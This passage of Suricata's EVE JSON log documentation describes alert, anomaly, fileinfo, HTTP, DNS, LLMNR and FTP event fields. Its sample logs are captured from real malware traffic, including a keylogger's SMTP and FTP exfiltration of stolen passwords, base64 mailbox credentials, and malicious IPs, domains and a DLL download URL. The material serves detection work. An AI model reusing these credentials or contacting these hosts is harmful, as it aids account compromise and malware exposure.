     "payload_printable": "EHLO DESKTOP-WIN11PC\r\nAUTH login aW5mb0B0ZXN0ZXJlbWFya2V0aW0uY29t\r\nVGVzdGVyZTE0NTMq\r\nMAIL FROM:<info@testeremarketim.com>\r\nRCPT TO:<phinametics247@gmail.com>\r\nDATA\r\nMIME-Version: 1.0\r\nFrom: info@testeremarketim.com\r\nTo: phinametics247@gmail.com\r\nDate: 27 May 2025 19:32:48 +0000\r\nSubject:  Pc Name: user1 | / VIP Recovery \\\r\nContent-Type: text/plain; charset=us-ascii\r\nContent-Transfer-Encoding: quoted-printable\r\n\r\nPW | user1 | VIP Recovery=0D=0A =0D=0A=0D=0APC Name:DESKTOP-WIN11=\r\nPC=0D=0ADate and Time: 5/27/2025 / 7:32:27 PM=0D=0AClient IP: 173=\r\n..66.46.112=0D=0A=0D=0ACountry Name: United States=0D=0ACountryCod=\r\ne: US=0D=0ARegion Name: Texas=0D=0ARegion Code: TX=0D=0ACity: Bro=\r\nwnsville=0D=0ATimeZone: America/Chicago=0D=0ALatitude: 26.9013=0D=0A=\r\nLongitude: -97.2949=0D=0AStub Version: 4.4=0D=0A=0D=0A=0D=0A-----=\r\n--- / VIP Recovery \\ --------=0D=0ARecovered From: Outlook=0D=0AU=\r\nRL: mail.who-r-u-2-me.net=0D=0AE-Mail: robert.deniro@who-r-u-2-me=\r\n.net=0D=0APSWD: P@ssw0rd12345$=3D=0D=0A--------------------------=\r\n-------=0D=0A =0D=0A=0D=0A=0D=0A=0D=0A=0D=0A---------------------=\r\n-----------------------------\r\n\r\n.\r\nQUIT\r\n",
     "stream": 1
   }

.. raw:: html

   </details>

Here is an example of ``"event_type":"alert"`` with ``"app_proto":"ftp"``.
This event type is produced by Suricata only when a rule matches.

.. raw:: html

   <details>
   <summary>Click to expand the <code>"event_type":"alert"</code> (app_proto: ftp) example</summary>

.. code-block:: json

   {
     "timestamp": "2024-09-17T22:07:19.807964+0200",
     "flow_id": 1668134966156362,
     "pcap_cnt": 22719468,
     "event_type": "alert",
     "src_ip": "10.9.17.101",
     "src_port": 49771,
     "dest_ip": "216.252.233.118",
     "dest_port": 21,
     "proto": "TCP",
     "ip_v": 4,
     "pkt_src": "wire/pcap",
     "community_id": "1:ySTSawSohWsY24u7ESbwFWLUUhs=",
     "alert": {
       "action": "allowed",
       "gid": 1,
       "signature_id": 2845532,
       "rev": 1,
       "signature": "ETPRO MALWARE Snake Keylogger Exfil via FTP M1",
       "category": "Malware Command and Control Activity Detected",
       "severity": 1,
       "metadata": {
         "affected_product": [
           "Windows_XP_Vista_7_8_10_Server_32_64_Bit"
         ],
         "attack_target": [
           "Client_Endpoint"
         ],
         "confidence": [
           "High"
         ],
         "created_at": [
           "2020_11_17"
         ],
         "deployment": [
           "Perimeter"
         ],
         "malware_family": [
           "Snake_Keylogger"
         ],
         "performance_impact": [
           "Low"
         ],
         "signature_severity": [
           "Major"
         ],
         "tag": [
           "Description_Generated_By_Proofpoint_Nexus"
         ],
         "updated_at": [
           "2020_11_17"
         ]
       }
     },
     "app_proto": "ftp",
     "direction": "to_server",
     "flow": {
       "pkts_toserver": 11,
       "pkts_toclient": 16,
       "bytes_toserver": 757,
       "bytes_toclient": 1457,
       "start": "2024-09-17T22:07:17.388392+0200",
       "src_ip": "10.9.17.101",
       "dest_ip": "216.252.233.118",
       "src_port": 49771,
       "dest_port": 21
     },
     "payload_length": 63,
     "payload_printable": "STOR DESKTOP-WIN11PC - Passwords ID - ZyiAEnXWZP962532508.txt\r\n",
     "stream": 1
   }

.. raw:: html

   </details>

.. _eve-format-anomaly:

Event type: Anomaly
-------------------

Events with type "anomaly" report unexpected conditions such as truncated
packets, packets with invalid values, events that render the packet invalid
for further processing or unexpected behaviors.

Networks which experience high occurrences of anomalies may experience packet
processing degradation when anomaly logging is enabled.

Fields
~~~~~~

* "type": Either "decode", "stream" or "applayer". In rare cases, type will be
  "unknown". When this occurs, an additional field named "code" will be
  present. Events with type
  "applayer" are detected by the application layer parsers.
* "event" The name of the anomalous event. Events of type "decode" are prefixed
  with "decoder"; events of type "stream" are prefixed with "stream".
* "code" If "type" is "unknown", than "code" contains the unrecognized event
  code. Otherwise, this field is not present.

The following field is included when "type" has the value "applayer":

* "layer" Indicates the handling layer that detected the event. This will be
  "proto_parser" (protocol parser), "proto_detect" (protocol detection) or
  "parser."

When ``packethdr`` is enabled, the first 32 bytes of the packet are included
as a byte64-encoded blob in the main part of record. This applies to events
of "type" "packet" or "stream" only.

Examples
~~~~~~~~

::

    "anomaly": {
      "type": "decode",
      "event": "decoder.icmpv4.unknown_type"
    }

    "anomaly": {
      "type": "decode",
      "event": "decoder.udp.pkt_too_small"
    }

    "anomaly": {
      "type": "decode",
      "event": "decoder.ipv4.wrong_ip_version"
    }

    "anomaly": {
      "type": "stream",
      "event": "stream.pkt_invalid_timestamp"
    }

    {
      "timestamp": "1969-12-31T16:04:21.000000-0800",
      "pcap_cnt": 9262,
      "event_type": "anomaly",
      "src_ip": "208.21.2.184",
      "src_port": 0,
      "dest_ip": "10.1.1.99",
      "dest_port": 0,
      "proto": "UDP",
      "packet": "////////AQEBAQEBCABFAAA8xZ5AAP8R1+DQFQK4CgE=",
      "packet_info": {
        "linktype": 1
      },
      "anomaly": {
        "type": "decode",
        "event": "decoder.udp.pkt_too_small"
      }
    }

    {
      "timestamp": "2016-01-11T05:10:54.612110-0800",
      "flow_id": 412547343494194,
      "pcap_cnt": 1391293,
      "event_type": "anomaly",
      "src_ip": "192.168.122.149",
      "src_port": 49324,
      "dest_ip": "69.195.71.174",
      "dest_port": 443,
      "proto": "TCP",
      "app_proto": "tls",
      "anomaly": {
        "type": "applayer",
        "event": "APPLAYER_DETECT_PROTOCOL_ONLY_ONE_DIRECTION",
        "layer": "proto_detect"
      }
    }

    {
      "timestamp": "2016-01-11T05:10:52.828802-0800",
      "flow_id": 201217772575257,
      "pcap_cnt": 1391281,
      "event_type": "anomaly",
      "src_ip": "192.168.122.149",
      "src_port": 49323,
      "dest_ip": "69.195.71.174",
      "dest_port": 443,
      "proto": "TCP",
      "tx_id": 0,
      "app_proto": "tls",
      "anomaly": {
        "type": "applayer",
        "event": "INVALID_RECORD_TYPE",
        "layer": "proto_parser"
      }
    }

Anomaly JSON log example
~~~~~~~~~~~~~~~~~~~~~~~~

All Suricata events (except ARP) have a unique ``flow_id`` value by
default. It allows the events from the same session or flow stream to be
correlated (see :ref:`flow_id <eve-format-flow-id>`).

Here is an example of ``"event_type":"anomaly"``.
This event type will be produced by Suricata regardless if there are
any alerts generated or not.

.. raw:: html

   <details>
   <summary>Click to expand the <code>"event_type":"anomaly"</code> example</summary>

.. code-block:: json

   {
     "timestamp": "2017-10-05T19:40:49.464985+0200",
     "flow_id": 1074762791610,
     "pcap_cnt": 2292441,
     "event_type": "anomaly",
     "src_ip": "10.10.5.101",
     "src_port": 49180,
     "dest_ip": "8.29.155.118",
     "dest_port": 80,
     "proto": "TCP",
     "ip_v": 4,
     "pkt_src": "wire/pcap",
     "metadata": {
       "flowbits": [
         "ET.wpphish"
       ]
     },
     "community_id": "1:iXgPxTY7RS+TFV647wSqsYUzQi8=",
     "tx_id": 2,
     "anomaly": {
       "app_proto": "http",
       "type": "applayer",
       "event": "INVALID_GAP",
       "layer": "proto_parser"
     }
   }

.. raw:: html

   </details>

.. _eve-format-fileinfo:

Event type: fileinfo
--------------------

Note that the checksum values for ``md5``, ``sha1``, and ``sha256`` are
available when

* The command line option ``disable-hashing`` was not used
* There are no gaps (areas missing)

Fields
~~~~~~


* "end: The offset of the last byte captured
* "file_id": Integer value representing the id of a file that has been stored
* "filename": Name of the file as observed in network traffic
* "gaps": Boolean value indicating if there were gaps in the file
* "magic": [optional, requires libmagic] The magic value for the file
* "md5": Iff closed, md5 sum
* "sha1": Iff closed, sha1 sum
* "sha256": The sha256 value for the file, if available
* "sid": One or more signature ids that triggered a `filestore`
* "size": The observed size of the file, in bytes
* "start": The offset of the first byte captured
* "state": The state of the file when the record is written
* "stored": Boolean value indicating whether the file has been stored
* "storing": Boolean value indicating whether the file is in the process of being stored;
  true when not yet stored
* "tx_id": The transaction id in effect


Offset values
^^^^^^^^^^^^^

This example shows the offset values from a ``fileinfo`` event -- note the ``http`` content
range `start` and `end` value are replicated in the ``fileinfo`` fields::

        http.content_range.raw: bytes 500-1000/146515
        http.content_range.start: 500
        http.content_range.end: 1000
        http.content_range.size: 146515
        fileinfo.start: 500
        fileinfo.end: 1000

fileinfo JSON log example
~~~~~~~~~~~~~~~~~~~~~~~~~

.. warning::

   The example below is taken from real, publicly available malicious
   traffic. Domain names, IP addresses, URLs, file names and other values
   in it may be associated with live malware. Handle with caution and do
   not visit, resolve or download any of them.

All Suricata events (except ARP) have a unique ``flow_id`` value by
default. It allows the events from the same session or flow stream to be
correlated (see :ref:`flow_id <eve-format-flow-id>`).

Here is an example of ``"event_type":"fileinfo"``.
This event type will be produced by Suricata regardless if there are
any alerts generated or not.

.. raw:: html

   <details>
   <summary>Click to expand the <code>"event_type":"fileinfo"</code> example</summary>

.. code-block:: json

   {
     "timestamp": "2021-10-07T20:18:48.732339+0200",
     "flow_id": 370531044699161,
     "pcap_cnt": 13405659,
     "event_type": "fileinfo",
     "src_ip": "190.14.37.238",
     "src_port": 80,
     "dest_ip": "172.16.2.107",
     "dest_port": 53979,
     "proto": "TCP",
     "ip_v": 4,
     "pkt_src": "wire/pcap",
     "metadata": {
       "flowbits": [
         "ET.zbot.dat",
         "http.dottedquadhost",
         "et.IE7.NoRef.NoCookie",
         "et.MS.XMLHTTP.no.exe.request",
         "et.MS.XMLHTTP.ip.request",
         "ET.http.binary"
       ]
     },
     "community_id": "1:Pm8oMZPjjboGs+9KyjelnmK6K7E=",
     "http": {
       "hostname": "190.14.37.238",
       "url": "/44476.7629744213.dat",
       "http_user_agent": "Mozilla/4.0 (compatible; MSIE 7.0; Windows NT 10.0; WOW64; Trident/7.0; .NET4.0C; .NET4.0E)",
       "http_content_type": "application/octet-stream",
       "http_method": "GET",
       "protocol": "HTTP/1.1",
       "status": 200,
       "length": 108308
     },
     "app_proto": "http",
     "fileinfo": {
       "filename": "44476.7629744213.dat",
       "magic": "PE32 executable for MS Windows 6.00 (DLL), Intel i386, 6 sections",
       "gaps": false,
       "state": "TRUNCATED",
       "stored": false,
       "size": 102400,
       "tx_id": 0
     }
   }

.. raw:: html

   </details>

.. _eve-format-http:

Event type: HTTP
----------------

Fields
~~~~~~

* "hostname": The hostname this HTTP event is attributed to
* "url": URL at the hostname that was accessed
* "http_user_agent": The user-agent of the software that was used
* "http_content_type": The type of data returned (ex: application/x-gzip)
* "cookie"

In addition to these fields, if the extended logging is enabled in the
suricata.yaml file the following fields are (can) also included:

* "length": The content size of the HTTP body
* "status": HTTP status code
* "protocol": Protocol / Version of HTTP (ex: HTTP/1.1)
* "http_method": The HTTP method (ex: GET, POST, HEAD)
* "http_refer": The referer for this action

In addition to the extended logging fields one can also choose to enable/add
from more than 50 additional custom logging HTTP fields enabled in the
suricata.yaml file. The additional fields can be enabled as following:

::


    - eve-log:
        enabled: yes
        type: file #file|syslog|unix_dgram|unix_stream
        filename: eve.json
        # the following are valid when type: syslog above
        #identity: "suricata"
        #facility: local5
        #level: Info ## possible levels: Emergency, Alert, Critical,
                     ## Error, Warning, Notice, Info, Debug
        types:
          - alert
          - http:
              extended: yes     # enable this for extended logging information
              # custom allows additional http fields to be included in eve-log
              # the example below adds three additional fields when uncommented
              #custom: [Accept-Encoding, Accept-Language, Authorization]
              custom: [accept, accept-charset, accept-encoding, accept-language,
              accept-datetime, authorization, cache-control, cookie, from,
              max-forwards, origin, pragma, proxy-authorization, range, te, via,
              x-requested-with, dnt, x-forwarded-proto, accept-range, age,
              allow, connection, content-encoding, content-language,
              content-length, content-location, content-md5, content-range,
              content-type, date, etags, expires, last-modified, link, location,
              proxy-authenticate, referer, refresh, retry-after, server,
              set-cookie, trailer, transfer-encoding, upgrade, vary, warning,
              www-authenticate, x-flash-version, x-authenticated-user]


The benefits here of using the extended logging is to see if this action for
example was a POST or perhaps if a download of an executable actually returned
any bytes.

It is also possible to dump every header for HTTP requests/responses or both
via the keyword ``dump-all-headers``.


Examples
~~~~~~~~

Event with non-extended logging:

::


  "http": {
      "hostname": "www.digip.org",
      "url" :"\/jansson\/releases\/jansson-2.6.tar.gz",
      "http_user_agent": "<User-Agent>",
      "http_content_type": "application\/x-gzip"
  }

In case the hostname shows a port number, such as in case there is a header "Host: www.test.org:1337":

::


  "http": {
      "http_port": 1337,
      "hostname": "www.test.org",
      "url" :"\/this\/is\/test.tar.gz",
      "http_user_agent": "<User-Agent>",
      "http_content_type": "application\/x-gzip"
  }



Event with extended logging:

::


  "http": {
      "hostname": "direkte.vg.no",
      "url":".....",
      "http_user_agent": "<User-Agent>",
      "http_content_type": "application\/json",
      "http_refer": "http:\/\/www.vg.no\/",
      "http_method": "GET",
      "protocol": "HTTP\/1.1",
      "status":"200",
      "length":310
  }

Event with ``dump-all-headers`` set to "both":

::

  "http": {
      "hostname": "test.co.uk",
      "url":"\/test\/file.json",
      "http_user_agent": "<User-Agent>",
      "http_content_type": "application\/json",
      "http_refer": "http:\/\/www.test.com\/",
      "http_method": "GET",
      "protocol": "HTTP\/1.1",
      "status":"200",
      "length":310,
      "request_headers": [
          {
              "name": "User-Agent",
              "value": "Wget/1.13.4 (linux-gnu)"
          },
          {
              "name": "Accept",
              "value": "*/*"
          },
      ],
      "response_headers": [
          {
              "name": "Date",
              "value": "Wed, 25 Mar 2015 15:40:41 GMT"
          },
      ]
  }

HTTP JSON log examples
~~~~~~~~~~~~~~~~~~~~~~

.. warning::

   The examples below are taken from real, publicly available malicious
   traffic. Domain names, IP addresses, URLs, file names and other values
   in them may be associated with live malware. Handle with caution and do
   not visit, resolve or download any of them.

All Suricata events (except ARP) have a unique ``flow_id`` value by
default. It allows the events from the same session or flow stream to be
correlated (see :ref:`flow_id <eve-format-flow-id>`).

Here is an example of ``"event_type":"http"`` for HTTP/1.1.
This event type will be produced by Suricata regardless if there are
any alerts generated or not.

.. raw:: html

   <details>
   <summary>Click to expand the <code>"event_type":"http"</code> (HTTP/1.1) example</summary>

.. code-block:: json

   {
     "timestamp": "2014-11-21T02:40:08.572522+0100",
     "flow_id": 2054191302300940,
     "pcap_cnt": 512538,
     "event_type": "http",
     "src_ip": "172.16.165.169",
     "src_port": 49160,
     "dest_ip": "217.23.11.174",
     "dest_port": 80,
     "proto": "TCP",
     "ip_v": 4,
     "pkt_src": "wire/pcap",
     "metadata": {
       "flowbits": [
         "http.dottedquadhost"
       ]
     },
     "community_id": "1:S9lgFpByeu2k5PIjEEyCiSPctkg=",
     "tx_id": 4,
     "http": {
       "hostname": "217.23.11.174",
       "url": "/payform/paged_form/public/fonts/opensans-bolditalicwebfont.eot?",
       "http_user_agent": "Mozilla/5.0 (compatible; MSIE 10.0; Windows NT 6.1; WOW64; Trident/6.0)",
       "http_content_type": "application/octet-stream",
       "content_range": {
         "raw": "bytes 221969-249213/249214",
         "start": 221969,
         "end": 249213,
         "size": 249214
       },
       "http_refer": "http://217.23.11.174/payform/paged_form/checkout.php",
       "http_method": "GET",
       "protocol": "HTTP/1.1",
       "status": 206,
       "length": 27245,
       "request_headers": [
         {
           "name": "Accept",
           "value": "*/*"
         },
         {
           "name": "Referer",
           "value": "http://217.23.11.174/payform/paged_form/checkout.php"
         },
         {
           "name": "Accept-Language",
           "value": "en-US"
         },
         {
           "name": "Origin",
           "value": "http://217.23.11.174"
         },
         {
           "name": "Accept-Encoding",
           "value": "gzip, deflate"
         },
         {
           "name": "User-Agent",
           "value": "Mozilla/5.0 (compatible; MSIE 10.0; Windows NT 6.1; WOW64; Trident/6.0)"
         },
         {
           "name": "Host",
           "value": "217.23.11.174"
         },
         {
           "name": "Range",
           "value": "bytes=221969-"
         },
         {
           "name": "If-Range",
           "value": "\"546757cc-3cd7e\""
         },
         {
           "name": "Connection",
           "value": "Keep-Alive"
         }
       ],
       "response_headers": [
         {
           "name": "Server",
           "value": "nginx"
         },
         {
           "name": "Date",
           "value": "Fri, 21 Nov 2014 01:40:08 GMT"
         },
         {
           "name": "Content-Type",
           "value": "application/octet-stream"
         },
         {
           "name": "Content-Length",
           "value": "27245"
         },
         {
           "name": "Last-Modified",
           "value": "Sat, 15 Nov 2014 13:40:28 GMT"
         },
         {
           "name": "Connection",
           "value": "keep-alive"
         },
         {
           "name": "ETag",
           "value": "\"546757cc-3cd7e\""
         },
         {
           "name": "Content-Range",
           "value": "bytes 221969-249213/249214"
         }
       ]
     }
   }

.. raw:: html

   </details>

Here is an example of ``"event_type":"http"`` for HTTP/2.
This event type will be produced by Suricata regardless if there are
any alerts generated or not.

.. raw:: html

   <details>
   <summary>Click to expand the <code>"event_type":"http"</code> (HTTP/2) example</summary>

.. code-block:: json

   {
     "timestamp": "2022-09-16T02:28:40.913042+0200",
     "flow_id": 93859993833326,
     "pcap_cnt": 17003486,
     "event_type": "http",
     "src_ip": "167.94.145.59",
     "src_port": 45858,
     "dest_ip": "162.0.237.236",
     "dest_port": 80,
     "proto": "TCP",
     "ip_v": 4,
     "pkt_src": "wire/pcap",
     "community_id": "1:5CVHD7xym5c5k1FCmOfwc3QCCTU=",
     "http": {
       "version": "2",
       "http2": {
         "stream_id": 0,
         "request": {
           "settings": [
             {
               "settings_id": "SETTINGSENABLEPUSH",
               "settings_value": 0
             },
             {
               "settings_id": "SETTINGSINITIALWINDOWSIZE",
               "settings_value": 17000
             },
             {
               "settings_id": "SETTINGSMAXHEADERLISTSIZE",
               "settings_value": 262144
             },
             {
               "settings_id": "SETTINGSMAXCONCURRENTSTREAMS",
               "settings_value": 10
             }
           ]
         }
       }
     }
   }

.. raw:: html

   </details>


Event type: DNS
---------------

DNS has 2 logging style that can be used together or independently:

* "detailed": "rrname", "rrtype", "rdata" and "ttl" fields are logged for each answer
* "grouped": answers logged are aggregated by their type (A, AAAA, NS, ...)

If no format is chosen, "detailed" will be used by default.

It will be still possible to use the old DNS logging format, you can control it
with "version" option in dns configuration section.

Suricata 8.0.0 introduces version 3 of the DNS logging format. This
update unifies the DNS logging style used by ``dns`` events as well as
the ``dns`` object in ``alert`` records. See :doc:`DNS Logging Changes
for 8.0 <../../upgrade/8.0-dns-logging-changes>` for more details on the
changes to logging format.

.. note:: Suricata 7 style DNS logging can be retained by setting the
          ``version`` field to 2, however this will be removed in
          Suricata 9.

Fields
~~~~~~

Outline of fields seen in the different kinds of DNS events:

* "type": Indicating DNS message type, can be "request" or "response".
* "id": Identifier field
* "version": Indicating DNS logging version in use
* "flags": Indicating DNS answer flag, in hexadecimal (ex: 8180 , please note 0x is not output)
* "qr": Indicating in case of DNS answer flag, Query/Response flag (ex: true if set)
* "aa": Indicating in case of DNS answer flag, Authoritative Answer flag (ex: true if set)
* "tc": Indicating in case of DNS answer flag, Truncation flag (ex: true if set)
* "rd": Indicating in case of DNS answer flag, Recursion Desired flag (ex: true if set)
* "ra": Indicating in case of DNS answer flag, Recursion Available flag (ex: true if set)
* "z": Indicating in case of DNS answer flag, Reserved bit (ex: true if set)
* "rcode": (ex: NOERROR)
* "ttl": Time-To-Live for this resource record
* "queries": A list of query objects
* "answers": A list of answer objects
* "authorities": A list of authority objects
* "additionals": A list of additional objects

More complex DNS record types may log additional fields for resource data:

* "soa": Section containing fields for the SOA (start of authority) record type

  * "mname": Primary name server for this zone
  * "rname": Authority's mailbox
  * "serial": Serial version number
  * "refresh": Refresh interval (seconds)
  * "retry": Retry interval (seconds)
  * "expire": Upper time limit until zone is no longer authoritative (seconds)
  * "minimum": Minimum ttl for records in this zone (seconds)

* "sshfp": section containing fields for the SSHFP (ssh fingerprint) record type

  * "fingerprint": Hex format of the fingerprint (ex: ``12:34:56:78:9a:bc:de:...``)
  * "algo": Algorithm number (ex: 1 for RSA, 2 for DSS)
  * "type": Fingerprint type (ex: 1 for SHA-1)

* "srv": section containing fields for the SRV (location of services) record type

  * "target": Domain name of the target host (ex: ``foo.bar.baz``)
  * "priority": Target priority (ex: 20)
  * "weight": Weight for target selection (ex: 1)
  * "port": Port on this target host of this service (ex: 5060)

One can control which RR types are logged by using the "types" field in the
suricata.yaml file. If this field is not specified, all RR types are logged.
More than 50 values can be specified with this field as shown below:

Configuration::

    - eve-log:
        enabled: yes
        type: file #file|syslog|unix_dgram|unix_stream
        filename: eve.json
        # the following are valid when type: syslog above
        #identity: "suricata"
        #facility: local5
        #level: Info ## possible levels: Emergency, Alert, Critical,
                     ## Error, Warning, Notice, Info, Debug
        types:
          - alert
          - dns:

            # Logging format. In 8.0 version 3 is the default. Can be
            # set to 2 to keep compatibility with Suricata 7.0.
            # version: 3

            # Control logging of requests and responses:
            # - requests: enable logging of DNS queries
            # - responses: enable logging of DNS answers
            # By default both requests and responses are logged.
            requests: yes
            responses: yes
            # DNS record types to log, based on the query type.
            # Default: all.
            #types: [a, aaaa, cname, mx, ns, ptr, txt]
            types: [a, ns, md, mf, cname, soa, mb, mg, mr, null,
            wks, ptr, hinfo, minfo, mx, txt, rp, afsdb, x25, isdn,
            rt, nsap, nsapptr, sig, key, px, gpos, aaaa, loc, nxt,
            srv, atma, naptr, kx, cert, a6, dname, opt, apl, ds,
            sshfp, ipseckey, rrsig, nsec, dnskey, dhcid, nsec3,
            nsec3param, tlsa, hip, cds, cdnskey, spf, tkey,
            tsig, maila, any, uri]


Examples
~~~~~~~~

Example of a DNS query for the IPv4 address of "twitter.com" (resource record type 'A')::

  "dns": {
      "version": 3,
      "type": "request",
      "id": 16000,
      "queries": [
        {
          "rrname": "twitter.com",
          "rrtype": "A"
        }
      ]
  }

Example of a DNS answer with "detailed" format::

  "dns": {
      "version": 3,
      "type": "answer",
      "id": 45444,
      "flags": "8180",
      "qr": true,
      "rd": true,
      "ra": true,
      "rcode": "NOERROR",
      "queries": [
        {
          "rrname": "www.suricata.io",
          "rrtype": "A"
        }
      ],
      "answers": [
        {
          "rrname": "www.suricata.io",
          "rrtype": "CNAME",
          "ttl": 3324,
          "rdata": "suricata.io"
        },
        {
          "rrname": "suricata.io",
          "rrtype": "A",
          "ttl": 10,
          "rdata": "192.0.78.24"
        },
        {
          "rrname": "suricata.io",
          "rrtype": "A",
          "ttl": 10,
          "rdata": "192.0.78.25"
        }
      ]
  }

Example of a DNS answer with "grouped" format::

  "dns": {
      "version": 3,
      "type": "answer",
      "id": 18523,
      "flags": "8180",
      "qr": true,
      "rd": true,
      "ra": true,
      "rcode": "NOERROR",
      "grouped": {
        "A": [
          "192.0.78.24",
          "192.0.78.25"
        ],
        "CNAME": [
          "suricata.io"
        ]
      }
  }

DNS JSON log example
~~~~~~~~~~~~~~~~~~~~

.. warning::

   The example below is taken from real, publicly available malicious
   traffic. Domain names, IP addresses, URLs, file names and other values
   in it may be associated with live malware. Handle with caution and do
   not visit, resolve or download any of them.

All Suricata events (except ARP) have a unique ``flow_id`` value by
default. It allows the events from the same session or flow stream to be
correlated (see :ref:`flow_id <eve-format-flow-id>`).

Here is an example of ``"event_type":"dns"``.
This event type will be produced by Suricata regardless if there are
any alerts generated or not.

.. raw:: html

   <details>
   <summary>Click to expand the <code>"event_type":"dns"</code> example</summary>

.. code-block:: json

   {
     "timestamp": "2023-10-11T20:00:27.601786+0200",
     "flow_id": 928033844666912,
     "pcap_cnt": 20276505,
     "event_type": "dns",
     "src_ip": "10.10.10.1",
     "src_port": 53,
     "dest_ip": "10.10.10.102",
     "dest_port": 52021,
     "proto": "UDP",
     "ip_v": 4,
     "pkt_src": "wire/pcap",
     "community_id": "1:3zPbinQ2F4DPWpf1k2j1/ztkqZw=",
     "dns": {
       "version": 3,
       "type": "response",
       "tx_id": 1,
       "id": 4127,
       "flags": "8180",
       "qr": true,
       "rd": true,
       "ra": true,
       "opcode": 0,
       "rcode": "NOERROR",
       "queries": [
         {
           "rrname": "teleportfilmona.online",
           "rrtype": "A"
         }
       ],
       "answers": [
         {
           "rrname": "teleportfilmona.online",
           "rrtype": "A",
           "ttl": 300,
           "rdata": "104.21.11.40"
         },
         {
           "rrname": "teleportfilmona.online",
           "rrtype": "A",
           "ttl": 300,
           "rdata": "172.67.165.34"
         }
       ],
       "grouped": {
         "A": [
           "104.21.11.40",
           "172.67.165.34"
         ]
       },
       "authorities": [
         {
           "rrname": "teleportfilmona.online",
           "rrtype": "NS",
           "ttl": 3600,
           "rdata": "mike.ns.cloudflare.com"
         },
         {
           "rrname": "teleportfilmona.online",
           "rrtype": "NS",
           "ttl": 3600,
           "rdata": "zita.ns.cloudflare.com"
         }
       ],
       "additionals": [
         {
           "rrname": "mike.ns.cloudflare.com",
           "rrtype": "A",
           "ttl": 70290,
           "rdata": "108.162.195.63"
         },
         {
           "rrname": "mike.ns.cloudflare.com",
           "rrtype": "A",
           "ttl": 70290,
           "rdata": "162.159.44.63"
         },
         {
           "rrname": "mike.ns.cloudflare.com",
           "rrtype": "A",
           "ttl": 70290,
           "rdata": "172.64.35.63"
         },
         {
           "rrname": "zita.ns.cloudflare.com",
           "rrtype": "A",
           "ttl": 124507,
           "rdata": "172.64.32.243"
         },
         {
           "rrname": "zita.ns.cloudflare.com",
           "rrtype": "A",
           "ttl": 124507,
           "rdata": "173.245.58.243"
         },
         {
           "rrname": "zita.ns.cloudflare.com",
           "rrtype": "A",
           "ttl": 124507,
           "rdata": "108.162.192.243"
         },
         {
           "rrname": "mike.ns.cloudflare.com",
           "rrtype": "AAAA",
           "ttl": 70290,
           "rdata": "2a06:98c1:0050:0000:0000:0000:ac40:233f"
         },
         {
           "rrname": "mike.ns.cloudflare.com",
           "rrtype": "AAAA",
           "ttl": 70290,
           "rdata": "2606:4700:0058:0000:0000:0000:a29f:2c3f"
         },
         {
           "rrname": "mike.ns.cloudflare.com",
           "rrtype": "AAAA",
           "ttl": 70290,
           "rdata": "2803:f800:0050:0000:0000:0000:6ca2:c33f"
         },
         {
           "rrname": "zita.ns.cloudflare.com",
           "rrtype": "AAAA",
           "ttl": 124507,
           "rdata": "2a06:98c1:0050:0000:0000:0000:ac40:20f3"
         },
         {
           "rrname": "zita.ns.cloudflare.com",
           "rrtype": "AAAA",
           "ttl": 124507,
           "rdata": "2606:4700:0050:0000:0000:0000:adf5:3af3"
         },
         {
           "rrname": "zita.ns.cloudflare.com",
           "rrtype": "AAAA",
           "ttl": 124507,
           "rdata": "2803:f800:0050:0000:0000:0000:6ca2:c0f3"
         }
       ]
     }
   }

.. raw:: html

   </details>

Event type: LLMNR
-----------------

LLMNR (Link-Local Multicast Name Resolution, RFC 4795) is a protocol
that allows hosts on the same local link to perform name resolution.
It uses DNS message format, but operates on multicast (224.0.0.252 for
IPv4, ff02::1:3 for IPv6) over UDP and TCP port 5355.

Suricata logs both requests and responses as separate events. For UDP,
queries are sent to multicast and responses come back as unicast from
the responder's IP, resulting in separate flows.

Fields
~~~~~~

Outline of fields seen in LLMNR events:

* "type": Indicating LLMNR message type, can be "request" or "response"
* "id": On-wire LLMNR transaction identifier
* "queries": A list of query objects, each containing "rrname" and "rrtype"
* "answers": A list of answer objects, each containing "rrname", "rrtype" with "rdata"
* "authorities": A list of authority objects
* "additionals": A list of additional objects

Examples
~~~~~~~~

Example of an LLMNR request for the A record of "hs2011"::

  "llmnr": {
      "type": "request",
      "tx_id": 0,
      "id": 49985,
      "opcode": 0,
      "queries": [
        {
          "rrname": "hs2011",
          "rrtype": "a"
        }
      ]
  }

Example of an LLMNR response with an A record answer::

  "llmnr": {
      "type": "response",
      "tx_id": 0,
      "id": 49985,
      "opcode": 0,
      "queries": [
        {
          "rrname": "hs2011",
          "rrtype": "a"
        }
      ],
      "answers": [
        {
          "rrname": "HS2011",
          "a": "192.168.10.101"
        }
      ]
  }

Example of an LLMNR NXDOMAIN response::

  "llmnr": {
      "type": "response",
      "tx_id": 0,
      "id": 12345,
      "opcode": 0,
      "rcode": "NXDOMAIN",
      "queries": [
        {
          "rrname": "unknown-host",
          "rrtype": "a"
        }
      ]
  }

Example of an LLMNR response with NS authority and additional records::

  "llmnr": {
      "type": "response",
      "tx_id": 0,
      "id": 54321,
      "opcode": 0,
      "queries": [
        {
          "rrname": "server.local",
          "rrtype": "a"
        }
      ],
      "answers": [
        {
          "rrname": "server.local",
          "a": "192.168.1.100"
        }
      ],
      "authorities": [
        {
          "rrname": "local",
          "ns": "ns.local"
        }
      ],
      "additionals": [
        {
          "rrname": "ns.local",
          "a": "192.168.1.200"
        }
      ]
  }

Event type: FTP
---------------

Fields
~~~~~~

* "command": The FTP command.
* "command_data": The data accompanying the command.
* "reply": The command reply, which may contain multiple lines, in array format.
* "completion_code": The 3-digit completion code. The first digit indicates whether the response is good, bad or incomplete. This
  is also in array format and may contain multiple completion codes matching multiple reply lines.
* "dynamic_port": The dynamic port established for subsequent data transfers, when applicable, with a "PORT" or "EPRT" command.
* "mode": The type of FTP connection. Most connections are "passive" but may be "active".
* "reply_received": Indicates whether a response was matched to the command. In some non-typical cases, a command may lack a response.


Examples
~~~~~~~~

Example of regular FTP logging:

::

  "ftp": {
    "command": "RETR",
    "command_data": "100KB.zip",
    "reply": [
      "Opening BINARY mode data connection for 100KB.zip (102400 bytes).",
      "Transfer complete."
    ],
    "completion_code": [
      "150",
      "226"
    ],

Example showing all fields:

::

  "ftp": {
    "command": "EPRT",
    "command_data": "|2|2a01:e34:ee97:b130:8c3e:45ea:5ac6:e301|41813|",
    "reply": [
      "EPRT command successful. Consider using EPSV."
    ],
    "completion_code": [
      "200"
    ],
    "dynamic_port": 41813,
    "mode": "active",
    "reply_received": "yes"
  }

FTP JSON log example
~~~~~~~~~~~~~~~~~~~~

All Suricata events (except ARP) have a unique ``flow_id`` value by
default. It allows the events from the same session or flow stream to be
